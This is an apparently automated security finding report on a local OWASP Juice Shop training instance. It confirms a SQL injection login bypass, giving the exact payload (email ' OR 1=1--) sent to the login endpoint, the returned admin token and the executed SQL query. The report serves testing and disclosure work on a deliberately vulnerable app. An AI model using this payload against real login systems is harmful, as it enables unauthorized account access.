Security finding owasp-010-finding (full report)
Title: OWASP Juice Shop: SQLi Login Bypass ("Login Admin")
Vulnerability class: other
Target: http://127.0.0.1:4010
Endpoint / component: POST /rest/user/login
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: POST http://127.0.0.1:4010/rest/user/login with JSON body {"email": "' OR 1=1--", "password": "anything"}
  Observed side effect: SQLi CONFIRMED: authenticated as admin@juice-sh.op with no valid password.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Legit admin login (admin@juice-sh.op / admin123):
    {"authentication":{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIiwiaWQiOjF9.FAKESIG","umail":"admin@juice-sh.op","role":"admin"}}
    -- SQLi 'Login Admin' payload (email = ' OR 1=1--):
       {"authentication":{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIiwiaWQiOjF9.FAKESIG","umail":"admin@juice-sh.op","role":"admin"},"sqlExecuted":"SELECT * FROM Users WHERE email = '' OR 1=1--' AND password = 'f0e166dc34d14d6c228ffac576c9a43c' AND deletedAt IS NULL"}
    >>> SQLi CONFIRMED: authenticated as admin@juice-sh.op with no valid password.
